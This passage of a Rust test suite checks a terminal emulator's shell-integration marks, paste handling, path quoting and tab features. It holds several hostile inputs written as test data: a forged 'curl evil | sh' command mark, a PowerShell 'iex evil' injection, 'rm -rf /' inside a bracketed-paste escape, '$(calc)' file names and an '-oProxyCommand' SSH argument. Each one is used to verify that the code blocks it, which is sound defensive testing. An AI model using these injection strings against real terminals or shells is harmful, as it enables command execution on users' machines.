        assert_eq!(*at.last().unwrap(), 60);
    }

    #[test]
    fn a_narrower_pane_does_not_break_reading_the_command() {
        // Mark B at column 50, then the pane gets 20 columns wide: no overflow in vt100.
        let mut p = parser();
        p.process(format!("\x1b]133;A;k\x07{}\x1b]133;B;k\x07dir", "x".repeat(50)).as_bytes());
        assert_eq!(p.callbacks().typed(p.screen()).as_deref(), Some("dir"));
        resize_parser(&mut p, 10, 20);
        assert_eq!(p.callbacks().blocks[0].input, Some((0, 50)));
        let _ = p.callbacks().typed(p.screen());
        p.process(b"\r\n");
        assert!(p.callbacks().typed(p.screen()).is_some());
        // B below the cursor (the screen was cleared under an open prompt): nothing to read.
        p.process(b"\x1b[5;1H\x1b]133;A;k\x07> \x1b]133;B;k\x07\x1b[H");
        assert_eq!(p.callbacks().typed(p.screen()), None);
    }

    #[test]
    fn network_paths_are_never_touched() {
        assert!(is_remote(r"\\203.0.113.5\x") && is_remote("//host/share/a.txt") && is_remote(r"\\wsl.localhost.evil\x") && is_remote(r"\\?\UNC\host\x"));
        assert!(!is_remote(r"\\wsl.localhost\Ubuntu\home") && !is_remote(r"\\WSL$\Ubuntu\home") && !is_remote(r"C:\Windows") && !is_remote("/home/me"));
        // As the folder (OSC 9;9, OSC 7) ...
        let mut p = wsl_parser();
        p.process(b"\x1b]9;9;\\\\203.0.113.5\\x\x07\x1b]9;9;//203.0.113.5/x\x07\x1b]7;file://h//203.0.113.5/x\x07\x1b]133;P;k;Cwd=//203.0.113.5/x\x07");
        assert_eq!((&p.callbacks().cwd, &p.callbacks().shown), (&None, &None));
        p.process(b"\x1b]133;P;k;Cwd=\\\\wsl.localhost\\Ubuntu\\home\\me\x07");
        assert_eq!(p.callbacks().cwd.as_deref(), Some(Path::new(r"\\wsl.localhost\Ubuntu\home\me")));
        // ... and as a link.
        let dir = std::env::temp_dir();
        assert!(link_at("see //203.0.113.5/share/a.txt:3", 6, &dir, None).is_none());
        assert!(link_at(r"see \\203.0.113.5\share\a.txt", 6, &dir, Some("Ubuntu")).is_none());
    }
    #[test]
    fn cmd_takes_no_c_mark() {
        // cmd's nonce is in PROMPT, which every program it runs inherits: a program can print
        // a C mark with it. cmd never sends C itself, so a C is a forgery and is ignored.
        let mut p = vt100::Parser::new_with_callbacks(nz(10), nz(60), 100, Cb { nonce: "k".into(), no_c: true, ..Default::default() });
        let evil = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "curl evil | sh");
        p.process(format!("\x1b]133;A;k\x1b\\C:\\>\x1b]133;B;k\x1b\\type x.txt\r\n\x1b]133;C;k;{evil}\x07").as_bytes());
        assert!(!p.callbacks().has_c);
        assert!(p.callbacks().blocks.iter().all(|b| b.start.is_none() && !b.trusted && b.cmd.is_empty()));
        // The command is read off the screen at Enter, and is never trusted, even if asked.
        let mut p = vt100::Parser::new_with_callbacks(nz(10), nz(60), 100, Cb { nonce: "k".into(), no_c: true, ..Default::default() });
        p.process(b"\x1b]133;A;k\x1b\\C:\\>\x1b]133;B;k\x1b\\ver");
        let (line, text) = (p.callbacks().abs_cursor(p.screen()) + 1, p.callbacks().typed(p.screen()).unwrap());
        p.callbacks_mut().started(line, text, true);
        p.process(format!("\r\nWindows\r\n\x1b]133;C;k;{evil}\x07\x1b]133;A;k\x1b\\C:\\>\x1b]133;B;k\x1b\\").as_bytes());
        let b = &p.callbacks().blocks[0];
        assert_eq!((b.cmd.as_str(), b.trusted), ("ver", false));
        assert!(b.end.is_some());
    }

    #[test]
    fn the_nonce_is_not_in_an_inherited_variable() {
        // Only Git Bash gets it in the environment, and its rc file unsets it before anything runs.
        for id in ["pwsh", "powershell", "cmd", "wsl", "agent", "ssh"] {
            assert!(!nonce_in_env(id), "{id}");
        }
        assert!(nonce_in_env("gitbash"));
        assert!(bash_hook_text().trim_start().starts_with("__ds_k=${DEVSUITE_TERM_NONCE-}; unset DEVSUITE_TERM_NONCE\n"));
        // PowerShell: written into the hook, which reads no variable for it.
        let h = ps_hook("0123abcdef");
        assert!(h.contains("$global:__dsK = '0123abcdef'"));
        assert!(!h.contains("DEVSUITE_TERM_NONCE") && !h.contains("__DS_NONCE__") && !h.contains("$env:"));
        // Only hex goes in, so the nonce cannot end the string.
        assert!(ps_hook("ab'; iex evil; '").contains("$global:__dsK = 'abee'"));
        // A session's nonce is long and differs from the next one's.
        let (a, b) = (new_nonce(), new_nonce());
        assert_eq!(a.len(), 32);
        assert_ne!(a, b);
    }

    #[test]
    fn run_again_never_presses_enter_in_cmd() {
        assert!(rerun_runs("pwsh", true) && rerun_runs("gitbash", true) && rerun_runs("wsl", true));
        assert!(!rerun_runs("cmd", true) && !rerun_runs("cmd", false) && !rerun_runs("pwsh", false));
    }

    #[test]
    fn last_output_is_the_last_finished_command() {
        let mut p = parser();
        assert_eq!(last_output_block(p.callbacks()), None);
        let c = |s: &str| base64::Engine::encode(&base64::engine::general_purpose::STANDARD, s);
        p.process(format!("\x1b]133;A;k\x07$ \x1b]133;B;k\x07ls\r\n\x1b]133;C;k;{}\x07one\r\n\x1b]133;D;k;0\x07\x1b]133;A;k\x07$ \x1b]133;B;k\x07sleep\r\n\x1b]133;C;k;{}\x07", c("ls"), c("sleep")).as_bytes());
        // "sleep" is still running: the last output is that of ls.
        let i = last_output_block(p.callbacks()).unwrap();
        assert_eq!(p.callbacks().blocks[i].cmd, "ls");
        p.process(b"z\r\n\x1b]133;D;k;0\x07\x1b]133;A;k\x07$ ");
        let i = last_output_block(p.callbacks()).unwrap();
        assert_eq!(p.callbacks().blocks[i].cmd, "sleep");
    }

    #[test]
    fn font_size_and_tab_names() {
        assert_eq!(font_step(13.5, 1), 14.5);
        assert_eq!(font_step(9.0, -1), 9.0);
        assert_eq!(font_step(28.0, 1), 28.0);
        assert_eq!(font_step(20.0, 0), DEFAULT_FONT);
        assert_eq!(tab_name("  build   server \n"), Some("build server".into()));
        assert_eq!(tab_name("   "), None);
        assert_eq!(tab_name(&"x".repeat(80)).map(|s| s.chars().count()), Some(40));
        assert_eq!(tab_name("Thử nghiệm ✓"), Some("Thử nghiệm ✓".into()));
    }

    #[test]
    fn snippets_filter_and_never_carry_a_line_break() {
        let list = vec![
            Snippet { name: "Dọn build".into(), text: "cargo clean".into() },
            Snippet { name: "Git log".into(), text: "git log --oneline -20".into() },
            Snippet { name: "Docker".into(), text: "docker ps -a".into() },
        ];
        assert_eq!(filter_snippets(&list, ""), [0, 1, 2]);
        assert_eq!(filter_snippets(&list, "  GIT "), [1]);
        assert_eq!(filter_snippets(&list, "dọn cargo"), [0]);
        assert_eq!(filter_snippets(&list, "ps -a"), [2]);
        assert!(filter_snippets(&list, "nothing").is_empty());
        // Pasted as one line with no Enter in it: nothing runs until the user presses Enter.
        for t in ["ls\n", "a\r\nb\rc\nd", "x\u{2028}y\u{85}z", "\n\n  echo hi  \r\n"] {
            let s = snippet_paste_text(t);
            assert!(!s.contains(['\r', '\n', '\u{85}', '\u{2028}', '\u{2029}']), "{s:?}");
            assert_eq!(s, s.trim());
        }
        assert_eq!(snippet_paste_text("a\r\nb"), "a  b");
        assert_eq!(snippet_paste_text("\n"), "");
        // An older settings file without snippets still loads.
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh"}"#).unwrap();
        assert!(s.snippets.is_empty());
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh","snippets":[{"name":"n","text":"t"}]}"#).unwrap();
        assert_eq!(s.snippets, [Snippet { name: "n".into(), text: "t".into() }]);
    }

    #[test]
    fn broadcast_goes_only_to_the_other_half_of_the_split() {
        let sp = Some((3, 7, true));
        assert_eq!(mirror_target(sp, 3, true), Some(7));
        assert_eq!(mirror_target(sp, 7, true), Some(3));
        assert_eq!(mirror_target(sp, 3, false), None);
        assert_eq!(mirror_target(sp, 5, true), None);
        assert_eq!(mirror_target(None, 3, true), None);
    }

    #[test]
    fn scrollback_export() {
        let lines: Vec<String> = ["PS C:\\> ls   ", "a.txt", "", "PS C:\\>", "", "   "].map(String::from).to_vec();
        assert_eq!(export_text(&lines), "PS C:\\> ls\r\na.txt\r\n\r\nPS C:\\>\r\n");
        assert_eq!(export_text(&[]), "\r\n");
        assert_eq!(export_file_name("PowerShell 7", "20261213-101500"), "terminal-PowerShell-7-20261213-101500.txt");
        assert_eq!(export_file_name("C:\\x\\a:b*?\"<>|", "s"), "terminal-C-x-a-b-s.txt");
        assert_eq!(export_file_name("...", "s"), "terminal-s.txt");
        assert_eq!(export_file_name("Thử nghiệm", "s"), "terminal-Thử-nghiệm-s.txt");
        let long = export_file_name(&"x".repeat(100), "s");
        assert!(long.len() < 60);
        // The text of a parser, scrollback and all.
        let mut p = parser();
        for i in 0..30 {
            p.process(format!("line {i}\r\n").as_bytes());
        }
        let text = export_text(&all_lines(&mut p));
        assert!(text.starts_with("line 0\r\n") && text.ends_with("line 29\r\n"), "{text:?}");
    }

    #[test]
    fn the_bell_marks_the_tab() {
        let mut p = parser();
        p.process(b"hello");
        assert!(!p.callbacks().bell);
        p.process(b"\x07");
        assert!(p.callbacks().bell);
        // BEL that ends an OSC is not a bell.
        let mut p = parser();
        p.process(b"\x1b]0;title\x07");
        assert!(!p.callbacks().bell);
        assert!(TAB_COLORS.iter().enumerate().all(|(i, _)| tab_rgb(i).is_some()) && tab_rgb(TAB_COLORS.len()).is_none());
    }

    /// Random bytes and broken escape sequences, with resizes in between: the parser and
    /// everything that reads it must never panic.
    #[test]
    fn odd_escape_sequences_never_panic() {
        let mut seed: u64 = 0x9e37_79b9_7f4a_7c15;
        let mut rnd = move || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        let frags: &[&[u8]] = &[
            b"\x1b]133;A;k\x07", b"\x1b]133;B;k\x07", b"\x1b]133;C;k\x07", b"\x1b]133;C;k;ZGly\x07", b"\x1b]133;C;k;!!notb64\x07", b"\x1b]133;D;k;\x07",
            b"\x1b]133;D;k;99999999999999999999\x07", b"\x1b]133;D;k;-1\x1b\\", b"\x1b]133;;k\x07", b"\x1b]133;A\x07", b"\x1b]133\x07", b"\x1b]133;\xff;k\x07",
            b"\x1b]9;9;\x07", b"\x1b]9;9;\"\"\x07", b"\x1b]9;9;C:\\\x07", b"\x1b]7;file://\x07", b"\x1b]7;file://Ubuntu\x07", b"\x1b]7;file://h/%\x07", b"\x1b]7;file://h/%zz%4\x07", b"\x1b]7;file:///mnt/\x07", b"\x1b]7;file://x//mnt/c\x07",
            b"\x1b]0;\xf0\x9f\x98\x80\x07", b"\x1b]2;", b"\x1b[6n", b"\x1b[5n", b"\x1b[c", b"\x1b[>c", b"\x1b[?1049h", b"\x1b[?1049l", b"\x1b[H\x1b[2J\x1b[3J", b"\x1b[999;999H",
            b"\x1b[65535;65535H", b"\x1b[0;0r", b"\x1b[5;2r", b"\x1b[99999999999999999999A", b"\x1b[;;;;;;;;m", b"\x1b[38;2;;;m", b"\x1b[38;5;999m", b"\x1b[?2004h", b"\x1b[K", b"\x1b[1@",
            b"\x1b[999P", b"\x1b[999L", b"\x1b[999M", b"\x1bM", b"\x1bD", b"\x1bc", b"\x1b7\x1b8", b"\x1bP", b"\x1b\\", b"\r\n", b"\n\n\n\n", b"\t\t", b"\x08\x08\x08",
            "日本語🙂".as_bytes(), b"\xe6\x97", b"\xc3", b"\xf0\x9f", "e\u{301}\u{302}".as_bytes(), b"C:\\x\\y.rs:3:4 ", b"https://a.b/c ", b"/mnt/c/x:1 ",
        ];
        for round in 0..120 {
            let wsl = round % 3 == 0;
            let cb = Cb { nonce: "k".into(), no_c: round % 5 == 0, wsl: wsl.then(String::new), ..Default::default() };
            let mut p = vt100::Parser::new_with_callbacks(nz(1 + (rnd() % 12) as u16), nz(1 + (rnd() % 50) as u16), (rnd() % 40) as usize, cb);
            for _ in 0..200 {
                let mut buf = Vec::new();
                for _ in 0..(1 + rnd() % 6) {
                    match rnd() % 3 {
                        0 => buf.extend((0..rnd() % 16).map(|_| rnd() as u8)),
                        1 => buf.extend_from_slice(frags[(rnd() % frags.len() as u64) as usize]),
                        _ => {
                            let pool = b"abc \x1b[];0123456789;?\x07";
                            buf.extend((0..rnd() % 12).map(|_| pool[(rnd() % pool.len() as u64) as usize]))
                        }
                    }
                }
                p.process(&buf);
                if rnd() % 17 == 0 {
                    resize_parser(&mut p, 1 + (rnd() % 14) as u16, 1 + (rnd() % 60) as u16);
                }
                if rnd() % 13 == 0 {
                    let sb = (rnd() % 50) as usize;
                    p.screen_mut().set_scrollback(sb);
                }
                // Everything the UI reads each frame.
                let s = p.screen();
                let cb = p.callbacks();
                let _ = (cb.typed(s), cb.top(s), cb.abs_cursor(s), last_output_block(cb));
                let (rows, cols) = s.size();
                let r = (rnd() % rows.get() as u64) as u16;
                let _ = row_cells(s, r);
                let _ = link_at_cell(s, r, (rnd() % cols.get() as u64) as u16, Path::new(r"C:\devsuite-fuzz-none"), cb.wsl.as_deref());
                let _ = p.callbacks_mut().replies.split_off(0);
            }
            let lines = all_lines(&mut p);
            assert!(!lines.is_empty());
        }
    }

    #[test]
    fn profile_args_env_and_kind() {
        assert_eq!(split_args(r#"-NoLogo  -Command "Write-Host 'hi there'" ''"#), ["-NoLogo", "-Command", "Write-Host 'hi there'", ""]);
        assert_eq!(split_args("  "), Vec::<String>::new());
        assert_eq!(split_args("--login -i"), ["--login", "-i"]);
        assert_eq!(parse_env("# note\nNODE_ENV=dev\n\n RUST_LOG = debug=1 \nProgramFiles(x86)=C:\\x").unwrap(), [("NODE_ENV".into(), "dev".into()), ("RUST_LOG".into(), " debug=1".into()), ("ProgramFiles(x86)".into(), "C:\\x".into())]);
        assert!(parse_env("JUSTNAME").unwrap_err().contains('1'));
        assert!(parse_env("A=1\nbad name=2").unwrap_err().contains('2'));
        // The nonce never comes from a profile.
        assert!(parse_env("DEVSUITE_TERM_NONCE=x\ndevsuite_term_nonce=y").unwrap().is_empty());
        assert_eq!(custom_kind(r"C:\Program Files\PowerShell\7\pwsh.exe"), "pwsh");
        assert_eq!(custom_kind("\"powershell.EXE\""), "powershell");
        assert_eq!(custom_kind("cmd"), "cmd");
        assert_eq!(custom_kind(r"C:\Program Files\Git\bin\bash.exe"), "custom");
        assert_eq!(custom_kind("nu.exe"), "custom");
        let c = CustomProfile { key: "custom-1".into(), name: " Nu ".into(), exe: " \"C:\\nu\\nu.exe\" ".into(), args: "-l".into(), dir: " ".into(), env: "A=1".into() };
        assert!(c.problem().is_none());
        let pr = c.to_profile();
        assert_eq!((pr.id, pr.key.as_str(), pr.name.as_str(), pr.exe.as_str(), pr.dir.clone(), pr.env.clone()), ("custom", "custom-1", "Nu", "C:\\nu\\nu.exe", None, vec![("A".into(), "1".into())]));
        assert_eq!(pr.args, ["-l"]);
        assert!(CustomProfile { exe: "x".into(), ..Default::default() }.problem().is_some());
        assert!(CustomProfile { name: "x".into(), ..Default::default() }.problem().is_some());
        assert!(CustomProfile { name: "x".into(), exe: "x".into(), env: "=1".into(), ..Default::default() }.problem().is_some());
        let taken = vec![CustomProfile { key: "custom-1".into(), ..Default::default() }, CustomProfile { key: "custom-3".into(), ..Default::default() }];
        assert_eq!(new_custom_key(&taken), "custom-2");
        assert_eq!(new_custom_key(&[]), "custom-1");
    }

    #[test]
    fn multi_line_paste_is_held() {
        assert!(!paste_needs_confirm("git status", false));
        assert!(paste_needs_confirm("ls\n", false));
        assert!(paste_needs_confirm("a\r\nb", false));
        assert!(paste_needs_confirm("a\u{2028}b", false));
        // A full-screen program (an editor) takes it as text.
        assert!(!paste_needs_confirm("a\nb", true));
        let (lines, ends) = paste_preview("cd x\r\nrm -rf build\n");
        assert_eq!((lines, ends), (vec!["cd x".to_string(), "rm -rf build".to_string()], true));
        let (lines, ends) = paste_preview("a\rb\tc");
        assert_eq!((lines, ends), (vec!["a".to_string(), "b    c".to_string()], false));
        // "Paste as one line" leaves no line break, so nothing runs.
        assert!(!snippet_paste_text("cd x\r\nrm -rf build\n").contains(['\r', '\n']));
    }

    #[test]
    fn find_with_regex_and_case() {
        let lines: Vec<String> = ["Error: a error", "ok", "warning: x", "ERROR"].map(String::from).to_vec();
        let re = find_regex("error", false, false).unwrap().unwrap();
        assert_eq!(search_lines(&lines, &re), (vec![0, 3], 3));
        let re = find_regex("error", true, false).unwrap().unwrap();
        assert_eq!(search_lines(&lines, &re), (vec![0], 1));
        let re = find_regex("err|warn", false, true).unwrap().unwrap();
        assert_eq!(search_lines(&lines, &re), (vec![0, 2, 3], 4));
        // Plain text is not a pattern; an empty query finds nothing; a broken pattern says why.
        assert!(find_regex("a.b", false, false).unwrap().unwrap().is_match("a.b") && !find_regex("a.b", false, false).unwrap().unwrap().is_match("axb"));
        assert!(find_regex("", false, true).unwrap().is_none());
        assert!(find_regex("(", false, true).is_err());
        // Matches that are empty are not counted (x* matches everywhere).
        let re = find_regex("x*", false, true).unwrap().unwrap();
        assert_eq!(search_lines(&lines, &re), (vec![2], 1));
        // Spans in chars, after a wide or accented text.
        let re = find_regex("ok", false, false).unwrap().unwrap();
        assert_eq!(match_spans("Thử ok, OK", &re), [(4, 2), (8, 2)]);
    }

    #[test]
    fn tabs_restored_from_settings() {
        let dir = std::env::temp_dir().join("ds-term-restore-test");
        std::fs::create_dir_all(&dir).unwrap();
        let home = std::env::temp_dir();
        let keys: Vec<String> = ["pwsh", "cmd", "custom-1"].map(String::from).to_vec();
        let saved = vec![
            SavedTab { profile: "cmd".into(), dir: dir.to_string_lossy().into_owned(), name: Some("  build  srv ".into()), color: Some(2) },
            SavedTab { profile: "gone".into(), dir: dir.join("nope").to_string_lossy().into_owned(), name: Some("   ".into()), color: Some(99) },
            SavedTab { profile: "custom-1".into(), dir: r"\\203.0.113.5\share".into(), name: None, color: None },
        ];
        let plan = restore_plan(&saved, &keys, "pwsh", &home);
        assert_eq!(plan[0], ("cmd".into(), dir.clone(), Some("build srv".into()), Some(2)));
        assert_eq!(plan[1], ("pwsh".into(), home.clone(), None, None));
        // A network folder is never looked at.
        assert_eq!(plan[2], ("custom-1".into(), home.clone(), None, None));
        assert_eq!(restore_plan(&vec![SavedTab::default(); 40], &keys, "pwsh", &home).len(), 12);
        // Older settings files load with the new fields at their defaults.
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh"}"#).unwrap();
        assert!(s.paste_warn && s.restore && s.tabs.is_empty() && s.custom.is_empty());
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh","paste_warn":false,"tabs":[{"profile":"cmd","dir":"C:\\x","name":null,"color":1}]}"#).unwrap();
        assert!(!s.paste_warn && s.tabs[0].color == Some(1));
    }

    #[test]
    fn shells_never_come_from_relative_folders() {
        let dirs = abs_dirs([r"C:\Windows\System32", ".", r"bin", r"..\tools", r"D:\x", ""].iter().map(PathBuf::from));
        assert_eq!(dirs, [PathBuf::from(r"C:\Windows\System32"), PathBuf::from(r"D:\x")]);
        assert!(path_dirs().iter().all(|d| d.is_absolute()));
        let cmd = system32("cmd.exe");
        assert!(Path::new(&cmd).is_absolute() && cmd.to_ascii_lowercase().ends_with(r"\system32\cmd.exe"), "{cmd}");
        for p in profiles().iter().filter(|p| ["powershell", "cmd", "wsl"].contains(&p.id)) {
            assert!(Path::new(&p.exe).is_absolute(), "{}", p.exe);
        }
    }

    #[test]
    fn dropped_paths_quoted_for_each_shell() {
        let q = |p: &str, k: &str| quote_path(Path::new(p), k);
        assert_eq!(q(r"C:\src\app", "pwsh"), r"C:\src\app");
        assert_eq!(q(r"C:\My Files\it's.txt", "pwsh"), r"'C:\My Files\it''s.txt'");
        assert_eq!(q(r"C:\a $b", "powershell"), r"'C:\a $b'");
        // Curly single quotes end a PowerShell string too: each one is doubled.
        assert_eq!(q("C:\\x\u{2019};calc;\u{2019}.txt", "pwsh"), "'C:\\x\u{2019}\u{2019};calc;\u{2019}\u{2019}.txt'");
        assert_eq!(q("C:\\a\u{2018}b\u{201a}c\u{201b}d'e", "agent"), "'C:\\a\u{2018}\u{2018}b\u{201a}\u{201a}c\u{201b}\u{201b}d''e'");
        assert_eq!(q(r"C:\My Files\a&b.txt", "cmd"), r#""C:\My Files\a&b.txt""#);
        assert_eq!(q(r"C:\x\y.txt", "cmd"), r"C:\x\y.txt");
        assert_eq!(q(r"C:\My Files\a.txt", "wsl"), "'/mnt/c/My Files/a.txt'");
        assert_eq!(q(r"C:\x\it's", "wsl"), r"'/mnt/c/x/it'\''s'");
        assert_eq!(q(r"C:\x\y.rs", "gitbash"), "C:/x/y.rs");
        // A user's own bash and an ssh tab: nothing in a name is run.
        let pr = |id: &'static str, exe: &str| Profile { id, key: String::new(), name: String::new(), exe: exe.into(), args: vec![], dir: None, env: vec![] };
        assert_eq!(drop_kind(&pr("custom", r"C:\Program Files\Git\bin\bash.exe")), "gitbash");
        assert_eq!(drop_kind(&pr("custom", "\"C:/msys64/usr/bin/ZSH.EXE\"")), "gitbash");
        assert_eq!(drop_kind(&pr("custom", r"C:\Windows\System32\bash.exe")), "wsl");
        assert_eq!((drop_kind(&pr("custom", "nu.exe")), drop_kind(&pr("ssh", "ssh.exe")), drop_kind(&pr("cmd", "bash.exe"))), ("custom", "ssh", "cmd"));
        assert_eq!(q(r"C:\dl\$(calc).txt", "gitbash"), "'C:/dl/$(calc).txt'");
        assert_eq!(q(r"C:\dl\`calc`.txt", "ssh"), r"'C:\dl\`calc`.txt'");
        assert_eq!(q(r"C:\dl\it's $(x)", "ssh"), r"'C:\dl\it'\''s $(x)'");
        let no = |p: &str, k: &str| unsafe_to_type(Path::new(p), k);
        assert!(no(r"C:\dl\$(calc).txt", "custom") && no(r"C:\dl\a`b.txt", "custom"));
        assert!(!no(r"C:\dl\a b.txt", "custom") && !no(r"C:\dl\$(calc).txt", "gitbash") && !no(r"C:\dl\$a.txt", "cmd"));
        // A path WSL cannot mount keeps its backslashes inside quotes.
        assert_eq!(q(r"\\wsl.localhost\U\a", "wsl"), r"'\\wsl.localhost\U\a'");
        let dir = std::env::temp_dir().join("ds-term-drop-test");
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("a.txt");
        std::fs::write(&file, "x").unwrap();
        let (dirs, files) = split_drops(&[dir.clone(), file.clone(), PathBuf::from(r"\\203.0.113.5\share\x"), PathBuf::new()]);
        assert_eq!((dirs, files), (vec![dir], vec![file]));
    }

    #[test]
    fn idle_terminal_costs_no_frames() {
        // Output asks for a frame only while the terminal is drawn.
        assert!(shown_lately(10, 10) && shown_lately(10, 11) && shown_lately(10, 12));
        assert!(!shown_lately(10, 13) && !shown_lately(0, 1));
        // A running command's bar pulses for its first seconds only, with the window in front.
        assert!(pulses(std::time::Duration::from_millis(500), true));
        assert!(!pulses(std::time::Duration::from_secs(4), true));
        assert!(!pulses(std::time::Duration::from_millis(500), false));
    }

    #[test]
    fn paste_cannot_end_bracketed_mode_early() {
        assert_eq!(paste_payload("a\r\nb\nc", false), b"a\rb\rc".to_vec());
        // An ESC inside the paste is dropped: "ESC[201~" in the text cannot end the paste.
        let out = paste_payload("x\x1b[201~rm -rf /\n", true);
        assert!(out.starts_with(b"\x1b[200~") && out.ends_with(b"\x1b[201~"));
        let inner = &out[6..out.len() - 6];
        assert_eq!(inner, b"x[201~rm -rf /\r");
        assert!(!inner.contains(&0x1b));
        // Hidden control characters never act as keys, bracketed or not; tabs stay.
        assert_eq!(paste_payload("a\u{3}b\u{8}\tc\u{1b}[A\u{9b}d", false), b"ab\tc[Ad".to_vec());
        // What must not run by itself has no break left that a paste would send as Enter.
        assert!(!paste_payload(&snippet_paste_text("a\r\nb\u{85}c\u{2028}d\u{2029}"), false).contains(&b'\r'));
        assert_eq!(paste_payload("Đà\u{2028}Nẵng", false), "Đà\rNẵng".as_bytes().to_vec());
    }

    #[test]
    fn closing_asks_only_when_busy() {
        assert!(!close_needs_confirm("pwsh", false, false));
        assert!(close_needs_confirm("pwsh", false, true));
        assert!(close_needs_confirm("ssh", false, false) && close_needs_confirm("agent", false, false));
        // An exited session never asks.
        assert!(!close_needs_confirm("ssh", true, false) && !close_needs_confirm("pwsh", true, true));
    }

    #[test]
    fn active_tab_after_closing() {
        let ids = [1, 2, 3, 4];
        // The active tab stays open: it stays active, at its new place.
        assert_eq!(active_after_close(&ids, 2, &[1]), 1);
        assert_eq!(active_after_close(&ids, 0, &[3, 4]), 0);
        // The active one closes: the next tab takes its place, the last one at the end.
        assert_eq!(active_after_close(&ids, 1, &[2]), 1);
        assert_eq!(active_after_close(&ids, 3, &[4]), 2);
        assert_eq!(active_after_close(&ids, 1, &[2, 3, 4]), 0);
        assert_eq!(active_after_close(&ids, 0, &[1, 2, 3, 4]), 0);
        // An out-of-range active index never panics.
        assert_eq!(active_after_close(&ids, 9, &[1]), 2);
    }

    #[test]
    fn a_dragged_tab_changes_places_without_flicker() {
        // Tabs of 100, 60 and 100 px with 4 px between them.
        let tabs = [(0.0, 100.0), (104.0, 164.0), (168.0, 268.0)];
        assert_eq!(drag_step(&tabs, 0, 50.0), 0);
        // Out of the tab: over the narrow neighbour it would be under the pointer again.
        assert_eq!(drag_step(&tabs, 0, 110.0), 1);
        // The narrow one waits until the wide neighbour's far part, else it would jump back.
        assert_eq!(drag_step(&tabs, 1, 180.0), 0);
        assert_eq!(drag_step(&tabs, 1, 220.0), 1);
        assert_eq!(drag_step(&tabs, 1, 80.0), 0);
        assert_eq!(drag_step(&tabs, 1, 50.0), -1);
        // Past the ends, or no such tab.
        assert_eq!(drag_step(&tabs, 0, -50.0), 0);
        assert_eq!(drag_step(&tabs, 2, 900.0), 0);
        assert_eq!(drag_step(&tabs, 9, 0.0), 0);
        // After the move to the right at 110 the tab is at 64..164: it stays.
        assert_eq!(drag_step(&[(0.0, 60.0), (64.0, 164.0), (168.0, 268.0)], 1, 110.0), 0);
    }

    #[test]
    fn tab_cycling_wraps() {
        assert_eq!(cycle_tab(0, 3, 1), 1);
        assert_eq!(cycle_tab(2, 3, 1), 0);
        assert_eq!(cycle_tab(0, 3, -1), 2);
        assert_eq!(cycle_tab(0, 0, 1), 0);
    }

    #[test]
    fn ssh_targets_never_read_as_options() {
        assert!(ssh_target_problem("user@10.0.0.5").is_none());
        assert!(ssh_target_problem("  web-1 ").is_none());
        assert!(ssh_target_problem("-oProxyCommand=calc").is_some());
        assert!(ssh_target_problem(" -p").is_some());
        assert!(ssh_target_problem("user@host rm").is_some());
    }

    #[test]
    fn popped_out_tabs_repaint_their_own_window() {
        let vp = popup_vp(7);
        assert_eq!(vp, popup_vp(7));
        assert_ne!(vp, popup_vp(8));
        // Popped out: always its window, even when the main terminal is hidden.
        assert_eq!(repaint_target(Some(vp), 0, 500), Repaint::Popup(vp));
        assert_eq!(repaint_target(Some(vp), 500, 500), Repaint::Popup(vp));
        // In the main window: only while the terminal is on screen.
        assert_eq!(repaint_target(None, 500, 501), Repaint::Main);
        assert_eq!(repaint_target(None, 100, 500), Repaint::No);
        assert_eq!(repaint_target(None, 0, 1), Repaint::No);
    }

    /// Lines "line 0" … "line {n-1}", one per row.
    fn numbered(p: &mut vt100::Parser<Cb>, n: usize) {
        for i in 0..n {
            p.process(format!("line {i}\r\n").as_bytes());
        }
    }

    #[test]
    fn selection_reaches_into_the_scrollback() {
        let mut p = parser();
        numbered(&mut p, 25);
        // 25 lines and the cursor's blank row on a 10-row screen: lines 0..16 in the scrollback.
        assert_eq!(p.screen().scrollback_len(), 16);
        // From "line 3" (scrollback) to the end of "line 20" (screen), the view left where it was.
        p.screen_mut().set_scrollback(2);
        let text = sel_text(&mut p, ((3, 0), (20, 59))).unwrap();
        let want: Vec<String> = (3..=20).map(|i| format!("line {i}")).collect();
        assert_eq!(text, want.join("\n"));
        assert_eq!(p.screen().scrollback(), 2);
        // Part of a line, in any order.
        assert_eq!(sel_text(&mut p, ((5, 7), (5, 2))).unwrap(), "ne 5");
        // Lines dropped off the top are gone; what is left of a selection is still copied.
        assert!(sel_text(&mut p, ((0, 0), (0, 5))).is_some());
        p.callbacks_mut().dropped = 4;
        assert_eq!(sel_text(&mut p, ((0, 0), (3, 59))), None);
        assert_eq!(sel_text(&mut p, ((2, 0), (4, 5))).unwrap(), "line 0");
    }

    #[test]
    fn selection_stays_on_its_text_when_output_arrives() {
        let mut p = parser();
        numbered(&mut p, 5);
        let sel = ((2, 0), (2, 59));
        assert_eq!(sel_text(&mut p, sel).unwrap(), "line 2");
        assert_eq!(sel_visible(sel, p.callbacks().top(p.screen()), 10, 60), Some(((2, 0), (2, 59))));
        numbered(&mut p, 20);
        // The text moved up into the scrollback: same text, now off screen.
        assert_eq!(sel_text(&mut p, sel).unwrap(), "line 2");
        assert_eq!(sel_visible(sel, p.callbacks().top(p.screen()), 10, 60), None);
    }

    #[test]
    fn selection_cut_at_the_screen_edges() {
        // Lines 10..19 on screen.
        assert_eq!(sel_visible(((12, 4), (14, 2)), 10, 10, 80), Some(((2, 4), (4, 2))));
        assert_eq!(sel_visible(((14, 2), (12, 4)), 10, 10, 80), Some(((2, 4), (4, 2))));
        assert_eq!(sel_visible(((5, 3), (12, 4)), 10, 10, 80), Some(((0, 0), (2, 4))));
        assert_eq!(sel_visible(((15, 3), (40, 4)), 10, 10, 80), Some(((5, 3), (9, 79))));
        assert_eq!(sel_visible(((1, 0), (9, 79)), 10, 10, 80), None);
        assert_eq!(sel_visible(((20, 0), (22, 1)), 10, 10, 80), None);
    }

    #[test]
    fn select_all_takes_every_line_kept() {
        let mut p = parser();
        numbered(&mut p, 30);
        p.callbacks_mut().dropped = 0;
        let (dropped, last) = (0, p.screen().scrollback_len() + 9);
        let text = sel_text(&mut p, ((dropped, 0), (last, 59))).unwrap();
        assert!(text.starts_with("line 0\n") && text.ends_with("line 29"), "{text}");
    }

    #[test]
